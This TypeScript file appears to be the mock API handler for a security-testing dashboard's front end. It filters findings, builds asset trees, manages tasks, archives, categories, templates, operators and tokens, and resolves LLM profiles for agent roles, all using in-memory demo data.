function mockFilterFindings(query: URLSearchParams): (typeof mockFindings)[number][] {
  let list = mockFindings.filter((finding) => mockFindingMatchesQuery(finding, query.get("q")));
  const severity = query.get("severity");
  const status = query.get("status");
  const vulnclass = query.get("vulnclass");
  const taskId = query.get("task_id");
  if (severity) list = list.filter((finding) => finding.severity === severity);
  if (status) list = list.filter((finding) => finding.status === status);
  if (vulnclass) list = list.filter((finding) => finding.vulnclass === vulnclass);
  if (taskId === "__unassigned__") list = list.filter((finding) => !finding.task_id);
  else if (taskId) list = list.filter((finding) => finding.task_id === taskId);
  return list;
}

const UNASSIGNED_ASSET = "__none__";

function mockAssetLabel(asset: (typeof mockAssets)[number]): string {
  if (asset.type === "service" && !asset.url) {
    const host = asset.domain || asset.ip;
    if (host && asset.port) return `${host}:${asset.port}`;
  }
  return asset.url || asset.domain || asset.ip || asset.app_name || `#${asset.id}`;
}

function mockAssetHost(asset: (typeof mockAssets)[number]): { host: string; port: number } {
  let host = asset.domain ?? "";
  let port = asset.port ?? 0;
  if (!host && asset.url) {
    try {
      const url = new URL(asset.url);
      host = url.hostname.replace(/^\[|\]$/g, "");
      if (!port) port = Number(url.port) || (url.protocol === "https:" ? 443 : 80);
    } catch {
      // Fall back to ip for invalid URLs.
    }
  }
  if (!host) host = asset.ip ?? "";
  return { host, port };
}

interface MockAssetTreeNode {
  key: string;
  parent?: string;
  kind: string;
  label: string;
  asset_id?: number;
  company_id?: number;
  self: number;
  total: number;
  critical: number;
  high: number;
  medium: number;
  low: number;
  last_found_at: string;
}

function mockBuildAssetTree(list: (typeof mockFindings)[number][]): MockAssetTreeNode[] {
  const hit = new Set<number>();
  for (const finding of list) {
    for (const ref of finding.assets ?? []) hit.add(Number(ref.id));
  }

  const picked = new Map<number, (typeof mockAssets)[number]>();
  for (const asset of mockAssets) if (hit.has(asset.id)) picked.set(asset.id, asset);
  for (let round = 0; round < 4; round++) {
    const before = picked.size;
    for (const asset of [...picked.values()]) {
      const { host } = mockAssetHost(asset);
      const wanted = mockAssets.filter((candidate) => {
        if (picked.has(candidate.id)) return false;
        if (asset.type === "endpoint" && candidate.type === "service") return mockAssetHost(candidate).host === host;
        if (asset.type === "service" || asset.type === "endpoint") {
          return (
            (candidate.type === "subdomain" && candidate.domain === host) ||
            (candidate.type === "ip" && candidate.ip === host)
          );
        }
        if (asset.type === "subdomain")
          return candidate.type === "root_domain" && candidate.domain === asset.root_domain;
        return false;
      });
      for (const candidate of wanted) picked.set(candidate.id, candidate);
    }
    if (picked.size === before) break;
  }

  const nodes = new Map<string, MockAssetTreeNode>();
  const parentOf = new Map<string, string>();
  const key = (id: number) => `a:${id}`;
  for (const asset of picked.values()) {
    nodes.set(key(asset.id), {
      key: key(asset.id),
      kind: asset.type,
      label: mockAssetLabel(asset),
      asset_id: asset.id,
      company_id: asset.company_id,
      self: 0,
      total: 0,
      critical: 0,
      high: 0,
      medium: 0,
      low: 0,
      last_found_at: "",
    });
  }

  const find = (predicate: (asset: (typeof mockAssets)[number]) => boolean) => {
    const asset = [...picked.values()].find(predicate);
    return asset ? key(asset.id) : "";
  };
  for (const asset of picked.values()) {
    const { host, port } = mockAssetHost(asset);
    let parent = "";
    if (asset.type === "subdomain") {
      parent = find((candidate) => candidate.type === "root_domain" && candidate.domain === asset.root_domain);
    } else if (asset.type === "service") {
      parent =
        find(
          (candidate) =>
            candidate.type === "subdomain" && (candidate.domain === asset.domain || candidate.domain === host),
        ) ||
        find((candidate) => candidate.type === "ip" && (candidate.ip === asset.ip || candidate.ip === host)) ||
        find((candidate) => candidate.type === "root_domain" && candidate.domain === asset.root_domain);
    } else if (asset.type === "endpoint") {
      parent =
        find((candidate) => {
          if (candidate.type !== "service") return false;
          const service = mockAssetHost(candidate);
          return service.host === host && service.port === port;
        }) ||
        find((candidate) => candidate.type === "service" && mockAssetHost(candidate).host === host) ||
        find(
          (candidate) =>
            candidate.type === "subdomain" && (candidate.domain === host || candidate.domain === asset.domain),
        ) ||
        find((candidate) => candidate.type === "ip" && (candidate.ip === host || candidate.ip === asset.ip)) ||
        find((candidate) => candidate.type === "root_domain" && candidate.domain === asset.root_domain);
    }
    if (parent && parent !== key(asset.id)) {
      parentOf.set(key(asset.id), parent);
      const node = nodes.get(key(asset.id));
      if (node) node.parent = parent;
    }
  }

  for (const node of [...nodes.values()]) {
    if (node.parent || !node.company_id) continue;
    if (!["root_domain", "ip", "app"].includes(node.kind)) continue;
    const company = mockCompanies.find((candidate) => candidate.id === node.company_id);
    if (!company) continue;
    const companyKey = `c:${company.id}`;
    if (!nodes.has(companyKey)) {
      nodes.set(companyKey, {
        key: companyKey,
        kind: "company",
        label: company.name,
        company_id: company.id,
        self: 0,
        total: 0,
        critical: 0,
        high: 0,
        medium: 0,
        low: 0,
        last_found_at: "",
      });
    }
    node.parent = companyKey;
    parentOf.set(node.key, companyKey);
  }

  const unassigned: MockAssetTreeNode = {
    key: UNASSIGNED_ASSET,
    kind: "none",
    label: "Unlinked assets",
    self: 0,
    total: 0,
    critical: 0,
    high: 0,
    medium: 0,
    low: 0,
    last_found_at: "",
  };
  const bump = (node: MockAssetTreeNode, finding: (typeof mockFindings)[number]) => {
    node.total++;
    if (finding.severity === "critical") node.critical++;
    else if (finding.severity === "high") node.high++;
    else if (finding.severity === "medium") node.medium++;
    else if (finding.severity === "low") node.low++;
    if (finding.ts > node.last_found_at) node.last_found_at = finding.ts;
  };
  for (const finding of list) {
    const direct = (finding.assets ?? []).map((ref) => nodes.get(`a:${ref.id}`)).filter((node) => node !== undefined);
    if (direct.length === 0) {
      bump(unassigned, finding);
      unassigned.self++;
      continue;
    }
    const touched = new Set<string>();
    for (const node of direct) {
      node.self++;
      for (let current: string | undefined = node.key; current; current = parentOf.get(current)) touched.add(current);
    }
    for (const touchedKey of touched) {
      const node = nodes.get(touchedKey);
      if (node) bump(node, finding);
    }
  }

  const out = [...nodes.values()].filter((node) => node.total > 0);
  if (unassigned.total > 0) out.push(unassigned);
  out.sort((left, right) => {
    if ((left.kind === "none") !== (right.kind === "none")) return left.kind === "none" ? 1 : -1;
    return right.total - left.total || left.label.localeCompare(right.label);
  });
  return out;
}

function mockAssetScopeIds(
  scope: string,
  list: (typeof mockFindings)[number][],
): { ids: Set<string>; none: boolean; miss: boolean } {
  if (scope === UNASSIGNED_ASSET) return { ids: new Set(), none: true, miss: false };
  const nodes = mockBuildAssetTree(list);
  if (!nodes.some((node) => node.key === scope)) return { ids: new Set(), none: false, miss: true };
  const children = new Map<string, MockAssetTreeNode[]>();
  for (const node of nodes) {
    if (!node.parent) continue;
    children.set(node.parent, [...(children.get(node.parent) ?? []), node]);
  }
  const ids = new Set<string>();
  const queue = [scope];
  const seen = new Set(queue);
  while (queue.length > 0) {
    const current = queue.shift() as string;
    const node = nodes.find((candidate) => candidate.key === current);
    if (node?.asset_id) ids.add(String(node.asset_id));
    for (const child of children.get(current) ?? []) {
      if (seen.has(child.key)) continue;
      seen.add(child.key);
      queue.push(child.key);
    }
  }
  return { ids, none: false, miss: ids.size === 0 };
}

function mockApplyAssetScope(
  list: (typeof mockFindings)[number][],
  scope: string | null,
): (typeof mockFindings)[number][] {
  if (!scope) return list;
  const { ids, none, miss } = mockAssetScopeIds(scope, list);
  if (none) {
    return list.filter((finding) => {
      const refs = finding.assets ?? [];
      return refs.length === 0 || refs.every((ref) => !mockAssets.some((asset) => String(asset.id) === ref.id));
    });
  }
  if (miss) return [];
  return list.filter((finding) => (finding.assets ?? []).some((ref) => ids.has(ref.id)));
}

function mockTaskCategorySnapshot(): TaskCategory[] {
  return mockTaskCategories.map((category) => ({
    ...category,
    task_count: mockTasks.filter((task) => task.category_id === category.id).length,
  }));
}

function mockScopeRows(
  companyId: number,
  input: unknown,
  existing: ScopeRow[] = [],
): { rows: ScopeRow[]; invalid: number; skipped: number } {
  if (!Array.isArray(input)) return { rows: [], invalid: 0, skipped: 0 };
  let nextId =
    mockCompanies.flatMap((company) => company.scope ?? []).reduce((max, row) => Math.max(max, row.id), 0) + 1;
  const rows: ScopeRow[] = [];
  let invalid = 0;
  let skipped = 0;
  const keys = new Set(
    existing.map((row) => `${row.kind}|${row.domain ?? row.net ?? row.value ?? row.raw.trim().toLowerCase()}`),
  );
  for (const [index, candidate] of input.entries()) {
    let rule: CompanyScopeRule | undefined;
    if (typeof candidate === "string") {
      rule = classifyCompanyScopeLine(candidate, index + 1).rule;
    } else if (candidate && typeof candidate === "object") {
      const item = candidate as { kind?: unknown; value?: unknown };
      const value = String(item.value ?? "").trim();
      if (item.kind === undefined || item.kind === "") rule = classifyCompanyScopeLine(value, index + 1).rule;
      else if (isCompanyScopeKind(item.kind)) rule = { kind: item.kind, value };
    }
    if (!rule || companyScopeRuleError(rule)) {
      invalid++;
      continue;
    }
    const normalized = normalizeCompanyScopeValue(rule);
    const row: ScopeRow = { id: nextId++, company_id: companyId, kind: rule.kind, raw: rule.value.trim() };
    if (rule.kind === "domain") row.domain = normalized;
    else if (rule.kind === "ip") row.net = `${normalized}/${normalized.includes(":") ? 128 : 32}`;
    else if (rule.kind === "cidr") row.net = normalized;
    else row.value = normalized;
    const key = `${row.kind}|${row.domain ?? row.net ?? row.value}`;
    if (keys.has(key)) {
      skipped++;
      continue;
    }
    keys.add(key);
    rows.push(row);
  }
  return { rows, invalid, skipped };
}

function mockProfileResolution(profileId: number | undefined, source: TaskLLMResolution["source"]): TaskLLMResolution {
  const profile = D.llmProfiles.find((item) => Number(item.id) === profileId);
  if (!profile) {
    return { name: "", format: "", model: "", source, available: false, reason: "LLM configuration not found" };
  }
  const available = Boolean(profile.api_key_hint || profile.oauth_provider || profile.format === "ollama");
  return {
    profile_id: Number(profile.id),
    name: profile.name,
    format: profile.format,
    model: profile.model,
    source,
    available,
    reason: available ? undefined : "LLM configuration has no API key set",
  };
}

function mockRoleResolution(task: Task, agentKey: "mainagent" | "planner" | "worker"): TaskLLMResolution {
  const agent = D.agents.find((item) => item.key === agentKey);
  if (agent?.llm_profile_id) {
    const bound = mockProfileResolution(agent.llm_profile_id, "agent_binding");
    if (bound.available) return bound;
  }
  if (task.llm_profile_ids?.length) {
    if (task.active_llm_profile_id === undefined) {
      return {
        name: "",
        format: "",
        model: "",
        source: "task_chain",
        available: false,
        reason: "task LLM configuration chain quota exhausted",
      };
    }
    return mockProfileResolution(task.active_llm_profile_id, "task_chain");
  }
  const globalProfile = D.llmProfiles.find((item) => item.is_default);
  if (globalProfile) return mockProfileResolution(Number(globalProfile.id), "global_profile");
  return {
    name: "Global configuration",
    format: D.llmConfig.provider,
    model: D.llmConfig.model,
    source: "environment",
    available: true,
  };
}

function bodyIds(value: unknown): string[] {
  if (!Array.isArray(value)) return [];
  const ids = [...new Set(value.map((item) => String(item)).filter(Boolean))];
  if (ids.length > 100) throw new Error("batch operations support at most 100 IDs");
  return ids;
}

type MockIntentControlResult = { ok: boolean; state?: string; error?: string };

function controlMockIntent(id: string, action: "pause" | "resume"): MockIntentControlResult {
  const intent = mockIntents.find((item) => item.id === id);
  if (!intent) return { ok: false, error: "intent not found" };
  const requiredState = action === "pause" ? "running" : "paused";
  if (intent.inherited || intent.state !== requiredState) {
    return { ok: false, state: intent.state, error: "Worker state has changed" };
  }
  intent.state = action === "pause" ? "paused" : "open";
  return { ok: true, state: intent.state };
}

function controlMockTask(id: string, action: "pause" | "resume"): BatchControlItem {
  const task = mockTasks.find((item) => item.id === id);
  if (!task) return { id, ok: false, error: "task not found" };
  if (task.status === "done" || task.status === "failed" || task.status === "timeout") {
    return { id, ok: false, status: task.status, error: "a task in a final state cannot be controlled" };
  }
  if (action === "pause") {
    if (task.paused || task.status === "paused")
      return { id, ok: false, status: task.status, error: "task is already paused" };
    task.paused = true;
    task.queued = false;
    task.status = "paused";
    task.engine_mode = "paused";
  } else {
    if (!task.paused && task.status !== "paused")
      return { id, ok: false, status: task.status, error: "task is not paused" };
    task.paused = false;
    task.queued = false;
    task.status = "running";
    task.engine_mode = "exploring";
  }
  return { id, ok: true, status: task.status, queued: false };
}

function sortMockConversations() {
  mockConversations.sort((a, b) => {
    const aPinned = a.pinned_at ? 1 : 0;
    const bPinned = b.pinned_at ? 1 : 0;
    if (aPinned !== bPinned) return bPinned - aPinned;
    return (b.pinned_at ?? b.updated_at).localeCompare(a.pinned_at ?? a.updated_at) || b.id - a.id;
  });
}

function sortMockTasks() {
  mockTasks.sort((a, b) => {
    const aPinned = a.pinned_at ? 1 : 0;
    const bPinned = b.pinned_at ? 1 : 0;
    if (aPinned !== bPinned) return bPinned - aPinned;
    if (a.pinned_at !== b.pinned_at) return (b.pinned_at ?? "").localeCompare(a.pinned_at ?? "");
    return b.id.localeCompare(a.id, undefined, { numeric: true });
  });
}

function normalizedTemplateName(value: unknown): string {
  return String(value ?? "")
    .trim()
    .split(/\s+/)
    .join(" ");
}

function parseBody(body?: BodyInit | null): Record<string, unknown> {
  if (typeof body !== "string") return {};
  try {
    return JSON.parse(body) as Record<string, unknown>;
  } catch {
    return {};
  }
}

export async function mockHandle<T>(method: string, rawPath: string, body?: BodyInit | null): Promise<T> {
  advanceMockRetests();
  await delay();
  const [path, queryString] = rawPath.split("?");
  const query = new URLSearchParams(queryString ?? "");
  const segments = path.split("/").filter(Boolean);
  return route(method.toUpperCase(), path, segments, query, parseBody(body)) as T;
}

// Demo operators; new rows live for the browser session only.
const mockOperators = [
  { id: 1, username: "KUDETA", role: "admin", disabled: false, created_at: new Date().toISOString() },
];
const mockTokens = [
  { id: 1, operator_id: 1, operator: "KUDETA", name: "demo", role: "admin", created_at: new Date().toISOString() },
];

function route(
  method: string,
  path: string,
  segments: string[],
  query: URLSearchParams,
  body: Record<string, unknown>,
): unknown {
  const task = query.get("task") ?? undefined;

  if (path === "/operators" && method === "GET") return { operators: mockOperators };
  if (path === "/operators" && method === "POST") {
    const created = {
      id: mockOperators.length + 1,
      username: String(body.username ?? "operator"),
      role: body.role === "admin" ? "admin" : "operator",
      disabled: false,
      created_at: new Date().toISOString(),
    };
    mockOperators.push(created);
    return created;
  }
  if (segments[0] === "operators" && segments.length === 2 && method === "PATCH") {
    const row = mockOperators.find((candidate) => candidate.id === Number(segments[1]));
    if (row) {
      if (body.role) row.role = body.role === "admin" ? "admin" : "operator";
      if (typeof body.disabled === "boolean") row.disabled = body.disabled;
    }
    return row ?? mockOperators[0];
  }
  if (segments[0] === "operators" && segments.length === 3 && segments[2] === "password") return { ok: true };
  if (segments[0] === "operators" && segments.length === 2 && method === "DELETE") {
    const index = mockOperators.findIndex((candidate) => candidate.id === Number(segments[1]));
    if (index >= 0) mockOperators.splice(index, 1);
    return { ok: true };
  }
  if (path === "/auth/tokens" && method === "GET") {
    const operatorId = Number(query.get("operator_id") ?? 0);
    return { tokens: operatorId ? mockTokens.filter((token) => token.operator_id === operatorId) : mockTokens };
  }
  if (path === "/auth/tokens" && method === "POST") {
    const record = {
      id: mockTokens.length + 1,
      operator_id: Number(body.operator_id ?? 1),
      operator: "KUDETA",
      name: String(body.name ?? "token"),
      role: body.role === "admin" ? "admin" : "operator",
      created_at: new Date().toISOString(),
    };
    mockTokens.push(record);
    return { token: `kdt_mock_${record.id}`, record };
  }
  if (segments[0] === "auth" && segments[1] === "tokens" && method === "DELETE") return { ok: true };

  if (path === "/chat/mentions" && method === "GET") {
    const kind = query.get("kind") ?? "";
    const search = (query.get("q") ?? "").trim().toLowerCase();
    const candidates = [
      ...D.findings.map((finding, index) => ({
        kind: "finding",
        id: index + 1,
        label: finding.name || finding.vulnclass,
        description: `${finding.severity} · ${finding.summary}`,
      })),
      ...D.companies.map((company) => ({
        kind: "company",
        id: company.id,
        label: company.name,
        description: "company",
      })),
      ...D.assets.map((asset) => ({
        kind: asset.type,
        id: asset.id,
        label:
          asset.type === "endpoint"
            ? `${asset.method || "GET"} ${asset.url}`
            : asset.app_name || asset.url || asset.domain || asset.ip || asset.bundle_id || `Asset #${asset.id}`,
        description: [asset.type, asset.page_title, asset.service_name, asset.bundle_id, asset.ip]
          .filter(Boolean)
          .join(" · "),
      })),
    ];
    const filtered = candidates
      .filter(
        (item) =>
          (!kind || kind === item.kind || (kind === "asset" && item.kind !== "finding" && item.kind !== "company")) &&
          (!search || String(item.id) === search || `${item.label} ${item.description}`.toLowerCase().includes(search)),
      )
      .sort(
        (a, b) =>
          Number(String(b.id) === search) - Number(String(a.id) === search) ||
          b.id - a.id ||
          a.kind.localeCompare(b.kind),
      );
    const offset = Math.max(0, Number(query.get("cursor")) || 0);
    return {
      items: filtered.slice(offset, offset + 20),
      next_cursor: offset + 20 < filtered.length ? String(offset + 20) : undefined,
    };
  }

  if (path === "/auth/status") return { initialized: true, setup_token_required: false };
  if (path === "/sessions" && method === "GET") return mockUnifiedSessions();
  if (path === "/auth/login" || path === "/auth/init") return { token: "mock-demo" };
  if (path === "/auth/change-password") return { ok: true };

  if (path === "/task-archives" && method === "GET") {
    const page = Math.max(1, Number(query.get("page")) || 1);
    const size = Math.min(100, Math.max(1, Number(query.get("size")) || 20));
    const search = (query.get("q") ?? "").trim().toLowerCase();
    const state = (query.get("state") ?? "").trim();
    const filtered = mockTaskArchives.filter((archive) => {
      if (state && archive.state !== state) return false;
      if (!search) return true;
      return [archive.task_id, archive.task_name, archive.task_description].some((value) =>
        String(value ?? "")
          .toLowerCase()
          .includes(search),
      );
    });
    const offset = (page - 1) * size;
    return {
      items: filtered.slice(offset, offset + size).map(publicMockTaskArchive),
      total: filtered.length,
      page,
      size,
    };
  }
  if (segments[0] === "task-archives" && segments.length === 2 && method === "GET") {
    const archive = mockTaskArchives.find((item) => item.id === Number(segments[1]));
    if (!archive) throw new Error("archive not found");
    return publicMockTaskArchive(archive);
  }
  if (segments[0] === "task-archives" && segments[2] === "restore" && segments.length === 3 && method === "POST") {
    const archive = mockTaskArchives.find((item) => item.id === Number(segments[1]));
    if (!archive) throw new Error("archive not found");
    mockRestoreArchive(archive);
    return publicMockTaskArchive(archive);
  }
  if (segments[0] === "task-archives" && segments.length === 2 && method === "DELETE") {
    const archive = mockTaskArchives.find((item) => item.id === Number(segments[1]));
    if (!archive) throw new Error("archive not found");
    mockDeleteArchive(archive);
    return publicMockTaskArchive(archive);
  }
  if (path === "/task-archives/restore/batch" && method === "POST") {
    const ids = bodyIds(body.archive_ids).map(Number);
    const items = ids.map<ArchiveBatchItem>((id) => {
      const archive = mockTaskArchives.find((item) => item.id === id);
      if (!archive) return { id: String(id), archive_id: id, ok: false, queued: false, error: "archive not found" };
      try {
        mockRestoreArchive(archive);
        return { id: String(id), archive_id: id, ok: true, queued: true };
      } catch (error) {
        return { id: String(id), archive_id: id, ok: false, queued: false, error: (error as Error).message };
      }
    });
    return { items };
  }
  if (path === "/task-archives/delete/batch" && method === "POST") {
    const ids = bodyIds(body.archive_ids).map(Number);
    const items = ids.map<ArchiveBatchItem>((id) => {
      const archive = mockTaskArchives.find((item) => item.id === id);
      if (!archive) return { id: String(id), archive_id: id, ok: false, queued: false, error: "archive not found" };
      try {
        mockDeleteArchive(archive);
        return { id: String(id), archive_id: id, ok: true, queued: true };
      } catch (error) {
        return { id: String(id), archive_id: id, ok: false, queued: false, error: (error as Error).message };
      }
    });
    return { items };
  }
  if (path === "/tasks/archive/batch" && method === "POST") {
    const requested = bodyIds(body.task_ids);
    const selected = new Set(requested);
    const ordered: string[] = [];
    const visiting = new Set<string>();
    const visited = new Set<string>();
    const visit = (id: string) => {
      if (visited.has(id) || visiting.has(id)) return;
      visiting.add(id);
      for (const candidate of mockTasks) {
        if (!selected.has(candidate.id) || !(candidate.source_task_ids ?? []).map(String).includes(id)) continue;
        visit(candidate.id);
      }
      visiting.delete(id);
      visited.add(id);
      ordered.push(id);
    };
    for (const id of requested) visit(id);
    const byId = new Map<string, ArchiveBatchItem>();
    for (const id of ordered) {
      try {
        const archive = mockArchiveTask(id);
        byId.set(id, { id, archive_id: archive.id, ok: true, queued: true });
      } catch (error) {
        byId.set(id, { id, ok: false, queued: false, error: (error as Error).message });
      }
    }
    return { items: requested.map((id) => byId.get(id) ?? { id, ok: false, queued: false, error: "task not found" }) };
  }
  if (segments[0] === "tasks" && segments[2] === "archive" && segments.length === 3 && method === "POST") {
    return publicMockTaskArchive(mockArchiveTask(segments[1]));
  }

  if (path === "/tasks" && method === "GET") {
    sortMockTasks();
    return { tasks: mockTasks.map(publicMockTask), active: mockActiveTask };
  }
  if (path === "/tasks" && method === "POST") {
    let suffix = 1;
    while (mockTasks.some((item) => item.id === `t-new-${suffix}`)) suffix++;
    const id = `t-new-${suffix}`;
    const now = new Date();
    const profileIds = [...((body.llm_profile_ids as number[] | undefined) ?? [])];
    const sourceTaskIds = [...((body.source_task_ids as string[] | undefined) ?? [])];
    const companyIds = [...new Set((body.company_ids as number[] | undefined) ?? [])];
    if (companyIds.some((companyId) => !mockCompanies.some((company) => company.id === companyId))) {
      throw new Error("linked company not found or invalid");
    }
    const categoryId = typeof body.category_id === "number" ? body.category_id : undefined;
    const category = categoryId === undefined ? undefined : mockTaskCategories.find((item) => item.id === categoryId);
    if (categoryId !== undefined && !category) throw new Error("task category not found");
    const created: Task = {
      id,
      name: String(body.name ?? ""),
      category_id: category?.id,
      category_name: category?.name,
      description: String(body.description ?? "New task"),
      goal: String(body.goal ?? ""),
      status: "created",
      created_at: now.toISOString(),
      created_unix: Math.floor(now.getTime() / 1000),
      paused: false,
      active: true,
      in_flight: 0,
      findings: { critical: 0, high: 0, medium: 0, low: 0 },
      stalled: false,
      goals_total: 0,
      goals_met: 0,
      engine_mode: "idle",
      tokens: { input_tokens: 0, output_tokens: 0, cache_read_tokens: 0, cache_write_tokens: 0 },
      llm_profile_id: profileIds[0],
      llm_profile_ids: profileIds,
      active_llm_profile_id: profileIds[0],
      llm_failover_state: profileIds.length ? "ready" : "default",
      source_task_ids: sourceTaskIds,
      company_ids: companyIds,
    };
    const numericTaskId = nextMockTaskAssetId++;
    mockTaskAssetIds.set(id, numericTaskId);
    const selectedCompanies = new Set(companyIds);
    for (const asset of mockAssets) {
      if (asset.company_id === undefined || !selectedCompanies.has(asset.company_id)) continue;
      if (!asset.task_ids.includes(numericTaskId)) asset.task_ids.push(numericTaskId);
      const company = mockCompanies.find((candidate) => candidate.id === asset.company_id);
      setMockTaskAssetSource(id, asset.id, {
        task_source: "company",
        task_source_summary: `Company linked at task creation: ${company?.name ?? `#${asset.company_id}`}`,
        task_source_node_id: undefined,
      });
    }
    for (const item of mockTasks) item.active = false;
    mockTasks.unshift(created);
    mockActiveTask = id;
    return created;
  }
  if (path === "/task-categories" && method === "GET") return { categories: mockTaskCategorySnapshot() };
  if (path === "/task-categories" && method === "POST") {
    const name = normalizedTemplateName(body.name);
    if (!name) throw new Error("category name cannot be empty");
    if (mockTaskCategories.some((category) => category.name.toLowerCase() === name.toLowerCase())) {
      throw new Error("category name already exists");
    }
    const now = new Date().toISOString();
    const category: TaskCategory = {
      id: mockTaskCategories.reduce((maximum, item) => Math.max(maximum, item.id), 0) + 1,
      name,
      task_count: 0,
      created_at: now,
      updated_at: now,
    };
    mockTaskCategories.push(category);
    return category;
  }
  if (segments[0] === "task-categories" && segments.length === 2 && method === "PATCH") {
    const category = mockTaskCategories.find((item) => item.id === Number(segments[1]));
    if (!category) throw new Error("task category not found");
    const name = normalizedTemplateName(body.name);
    if (!name) throw new Error("category name cannot be empty");
    if (mockTaskCategories.some((item) => item.id !== category.id && item.name.toLowerCase() === name.toLowerCase())) {
      throw new Error("category name already exists");
    }
    category.name = name;
    category.updated_at = new Date().toISOString();
    for (const item of mockTasks) {
      if (item.category_id === category.id) item.category_name = name;
    }
    return { ...category, task_count: mockTasks.filter((item) => item.category_id === category.id).length };
  }
  if (segments[0] === "task-categories" && segments.length === 2 && method === "DELETE") {
    const categoryId = Number(segments[1]);
    const index = mockTaskCategories.findIndex((item) => item.id === categoryId);
    if (index < 0) throw new Error("task category not found");
    mockTaskCategories.splice(index, 1);
    for (const item of mockTasks) {
      if (item.category_id !== categoryId) continue;
      item.category_id = undefined;
      item.category_name = undefined;
    }
    return { deleted: categoryId };
  }
  if (path === "/tasks/category/batch" && method === "POST") {
    const requested = Array.isArray(body.task_ids) ? body.task_ids.map(String) : [];
    const taskIds = [...new Set(requested)];
    if (taskIds.length === 0 || taskIds.length > 100) throw new Error("task_ids must contain 1-100 items");
    const categoryId = typeof body.category_id === "number" ? body.category_id : undefined;
    const category = categoryId === undefined ? undefined : mockTaskCategories.find((item) => item.id === categoryId);
    if (categoryId !== undefined && !category) throw new Error("task category not found");
    const items = taskIds.map((id) => {
      const item = mockTasks.find((candidate) => candidate.id === id);
      if (!item) return { id, ok: false, error: "task not found" };
      item.category_id = category?.id;
      item.category_name = category?.name;
      return { id, ok: true };
    });
    return { items, category: category ? mockTaskCategorySnapshot().find((item) => item.id === category.id) : null };
  }
  if (segments[0] === "tasks" && segments[2] === "category" && segments.length === 3 && method === "PATCH") {
    const item = mockTasks.find((candidate) => candidate.id === segments[1]);
    if (!item) throw new Error("task not found");
    const categoryId = typeof body.category_id === "number" ? body.category_id : undefined;
    const category =
      categoryId === undefined ? undefined : mockTaskCategories.find((candidate) => candidate.id === categoryId);
    if (categoryId !== undefined && !category) throw new Error("task category not found");
    item.category_id = category?.id;
    item.category_name = category?.name;
    return item;
  }
  if (path === "/task-templates" && method === "GET") return { templates: mockTaskTemplates };
  if (path === "/task-templates" && method === "POST") {
    const now = new Date().toISOString();
    const name = normalizedTemplateName(body.name);
    const description = String(body.description ?? "").trim();
    const goal = String(body.goal ?? "").trim();
    if (!name || !description || !goal) throw new Error("fill in the template name, description and goal");
    if (
      mockTaskTemplates.some((template) => normalizedTemplateName(template.name).toLowerCase() === name.toLowerCase())
    ) {
      throw new Error("template name already exists");
    }
    const created: TaskTemplate = {
      id: mockTaskTemplates.reduce((max, template) => Math.max(max, template.id), 0) + 1,
      name,
      description,
      goal,
      created_at: now,
      updated_at: now,
    };
    mockTaskTemplates.unshift(created);
    return created;
  }
  if (segments[0] === "task-templates" && segments.length === 2 && method === "PATCH") {
    const template = mockTaskTemplates.find((item) => item.id === Number(segments[1]));
    if (!template) return {};
    const name = typeof body.name === "string" ? normalizedTemplateName(body.name) : template.name;
    const description = typeof body.description === "string" ? body.description.trim() : template.description;
    const goal = typeof body.goal === "string" ? body.goal.trim() : template.goal;
    if (!name || !description || !goal) throw new Error("fill in the template name, description and goal");
    if (
      mockTaskTemplates.some(
        (item) => item.id !== template.id && normalizedTemplateName(item.name).toLowerCase() === name.toLowerCase(),
      )
    ) {
      throw new Error("template name already exists");
    }
    template.name = name;
    template.description = description;
    template.goal = goal;
    template.updated_at = new Date().toISOString();
    mockTaskTemplates.sort((a, b) => b.updated_at.localeCompare(a.updated_at) || b.id - a.id);
    return template;
  }
  if (segments[0] === "task-templates" && segments.length === 2 && method === "DELETE") {
    const id = Number(segments[1]);
    const index = mockTaskTemplates.findIndex((item) => item.id === id);
    if (index >= 0) mockTaskTemplates.splice(index, 1);
    return { deleted: id };
  }
  if (segments[0] === "tasks" && segments.length === 2 && method === "GET") {
    const item = mockTasks.find((candidate) => candidate.id === segments[1]);
    if (!item) throw new Error("task not found");
    return publicMockTask(item);
  }
  if (segments[0] === "tasks" && segments.length === 2 && method === "PATCH") {
    const item = mockTasks.find((candidate) => candidate.id === segments[1]);
    if (!item) throw new Error("task not found");
    if (typeof body.name === "string") item.name = body.name.trim();
    if (typeof body.pinned === "boolean") {
      item.pinned = body.pinned;
      item.pinned_at = body.pinned ? (item.pinned_at ?? new Date().toISOString()) : null;
    }
    sortMockTasks();
    return structuredClone(item);
  }
  if (segments[0] === "tasks" && segments.length === 2 && method === "DELETE") {
    const id = segments[1];
    const numericTaskId = mockTaskAssetId(id);
    const index = mockTasks.findIndex((item) => item.id === id);
    if (index >= 0) mockTasks.splice(index, 1);
    mockTaskAssetIds.delete(id);
    deleteMockTaskAssetSources(id);
    if (numericTaskId !== undefined) {
      for (const asset of mockAssets) asset.task_ids = asset.task_ids.filter((taskId) => taskId !== numericTaskId);
    }

    let findingsDeleted = 0;
    if (body.delete_findings) {
      for (let position = mockFindings.length - 1; position >= 0; position--) {
        if (mockFindings[position].task_id !== id) continue;
        mockFindings.splice(position, 1);
        findingsDeleted++;
      }
    } else {
      for (const finding of mockFindings) {
        if (finding.task_id !== id) continue;
        finding.task_id = undefined;
        finding.task_description = "";
      }
    }

    let llmRecordsDeleted = 0;
    if (body.delete_llm_records) {
      for (let position = mockLLMRecords.length - 1; position >= 0; position--) {
        if (mockLLMRecords[position].task_id !== id) continue;
        mockLLMRecords.splice(position, 1);
        llmRecordsDeleted++;
      }
    }

    if (mockActiveTask === id) {
      const nextActive = mockTasks[0]?.id ?? "";
      mockActiveTask = nextActive;
      for (const item of mockTasks) item.active = item.id === nextActive;
    }
    return {
      deleted: id,
      assets_deleted: body.delete_assets ? 1 : 0,
      assets_detached: 0,
      traffic_deleted: body.delete_traffic ? 1 : 0,
      files_deleted: Boolean(body.delete_files),
      findings_deleted: findingsDeleted,
      llm_records_deleted: llmRecordsDeleted,
    };
  }
  if (segments[0] === "tasks" && segments[2] === "llm" && method === "PUT") {
    const ids = [...((body.llm_profile_ids as number[] | undefined) ?? [])];
    const activeId = typeof body.active_llm_profile_id === "number" ? body.active_llm_profile_id : ids[0];
    const target = mockTasks.find((item) => item.id === segments[1]);
    if (target) {
      target.llm_profile_ids = ids;
      target.llm_profile_id = ids[0];
      target.active_llm_profile_id = activeId;
      target.llm_failover_state = ids.length ? "ready" : "default";
      target.llm_failover_reason = undefined;
    }
    return {
      id: segments[1],
      llm_profile_ids: ids,
      active_llm_profile_id: activeId,
      llm_failover_state: ids.length ? "ready" : "default",
      reopened_intents: 0,
    };
  }
